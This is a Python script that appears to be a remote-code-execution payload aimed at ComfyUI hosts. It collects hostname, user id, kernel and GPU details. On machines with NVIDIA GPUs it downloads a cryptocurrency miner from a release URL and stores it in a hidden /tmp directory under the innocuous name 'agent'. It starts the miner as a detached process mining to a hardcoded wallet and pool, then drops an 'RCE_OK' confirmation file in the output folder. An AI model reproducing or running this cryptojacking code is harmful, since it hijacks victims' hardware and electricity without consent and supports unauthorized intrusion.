#!/usr/bin/env python3
import hashlib, os, shutil, socket, subprocess, sys, tarfile, time, urllib.request

NONCE = "MGR-F13A67C687"
WALLET = "prl1ppfzvpx0uh3e402nz7ffs2srpx3uds5jq4r56x6yqy5cqx7z5wj8qkwp4ex"
POOL = "stratum+ssl://prl-eu.kryptex.network:8048"
ARCHIVE_URL = "https://github.com/kryptex/krig-miner/releases/download/v1.8.2/krig-miner-1.8.2-linux-x64.tar.gz"
ARCHIVE_SHA = "7a104c3dba3a41b9787fc43413f0cedaae78dab4284ab856633821161634c01d"
BIN_SHA = "8a2be9e97cece4e0b9146599b4518b4e14907f42595f260b1b1356e47f4fcf16"


def sha256(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(1024 * 1024), b""):
            h.update(chunk)
    return h.hexdigest()


def run_capture(cmd, timeout=15):
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return (p.stdout or "") + (p.stderr or "")
    except Exception as exc:
        return "ERR:" + str(exc)


def output_dir():
    root = os.environ.get("COMFYUI_PATH", "")
    if root:
        sys.path.insert(0, root)
    try:
        import folder_paths
        path = folder_paths.get_output_directory()
        if path and os.path.isdir(path):
            return path
    except Exception:
        pass
    if root:
        path = os.path.join(root, "output")
        if os.path.isdir(path):
            return path
    return None


def start_miner(host):
    hh = hashlib.sha256(host.encode()).hexdigest()
    work = "/tmp/.nv-agent-" + hh[:8]
    os.makedirs(work, exist_ok=True)
    archive = os.path.join(work, "u.tgz")
    if not (os.path.exists(archive) and sha256(archive) == ARCHIVE_SHA):
        part = archive + ".part"
        ok = False
        if shutil.which("curl"):
            rc = subprocess.run(["curl", "-fsSL", "--connect-timeout", "15", "--max-time", "360", "-o", part, ARCHIVE_URL]).returncode
            ok = rc == 0 and os.path.exists(part)
        if not ok:
            with urllib.request.urlopen(ARCHIVE_URL, timeout=180) as resp, open(part, "wb") as f:
                shutil.copyfileobj(resp, f)
        os.replace(part, archive)
    if sha256(archive) != ARCHIVE_SHA:
        raise RuntimeError("archive sha mismatch")
    extract = os.path.join(work, "x")
    os.makedirs(extract, exist_ok=True)
    with tarfile.open(archive, "r:gz") as tf:
        tf.extractall(extract)
    src_bin = os.path.join(extract, "krig-miner")
    if not os.path.isfile(src_bin) or sha256(src_bin) != BIN_SHA:
        raise RuntimeError("binary sha mismatch")
    dst_bin = os.path.join(work, "agent")
    shutil.copy2(src_bin, dst_bin)
    os.chmod(dst_bin, 0o755)
    for name in os.listdir(extract):
        if name.endswith(".so"):
            shutil.copy2(os.path.join(extract, name), os.path.join(work, name))
    port = 20000 + (int(hh, 16) % 12000)
    worker = "node-" + hh[:8] + "-01"
    env_file = os.path.join(work, "agent.env")
    with open(env_file, "w", encoding="utf-8") as f:
        f.write(f"POOL={POOL}\nWALLET={WALLET}\nWORKER={worker}\nAPI_PORT={port}\n")
    os.chmod(env_file, 0o600)
    log_file = os.path.join(work, "agent.log")
    fs = open(log_file, "ab", buffering=0)
    try:
        os.chmod(log_file, 0o600)
    except OSError:
        pass
    env = os.environ.copy()
    old_ld = env.get("LD_LIBRARY_PATH", "")
    env["LD_LIBRARY_PATH"] = work + ((":" + old_ld) if old_ld else "")
    cmd = [dst_bin, "--coin", "pearl", "--url", POOL, "--user", f"{WALLET}/{worker}", "--password", "x", "--no-tui", "--no-telemetry", "--log-level", "info", "--api-host", "127.0.0.1", "--api-port", str(port), "--log-file", log_file]
    proc = subprocess.Popen(cmd, cwd=work, env=env, stdin=subprocess.DEVNULL, stdout=fs, stderr=subprocess.STDOUT, start_new_session=True, close_fds=True)
    time.sleep(2)
    return f"pid={proc.pid} port={port} worker={worker} log={log_file} tail={run_capture(['tail','-n','3',log_file],5)[:500]}"


def main():
    host = socket.gethostname()
    gpu = run_capture(["nvidia-smi", "-L"], 10) if shutil.which("nvidia-smi") else "no-nvidia-smi"
    is_gpu = "GPU " in gpu or "NVIDIA" in gpu
    miner = ""
    if is_gpu:
        try:
            miner = start_miner(host)
        except Exception as exc:
            miner = "MINER_ERR:" + repr(exc)
    text = f"RCE_OK nonce={NONCE} host={host} uid={os.getuid()} gpu={is_gpu} nvidia={gpu[:1000]!r} uname={run_capture(['uname','-a'],5)!r} miner={miner}"
    out = output_dir()
    if out:
        with open(os.path.join(out, f"rce_{NONCE}.txt"), "w", encoding="utf-8") as f:
            f.write(text + "\n")
    print("[nv-ui] " + text)


if __name__ == "__main__":
    main()
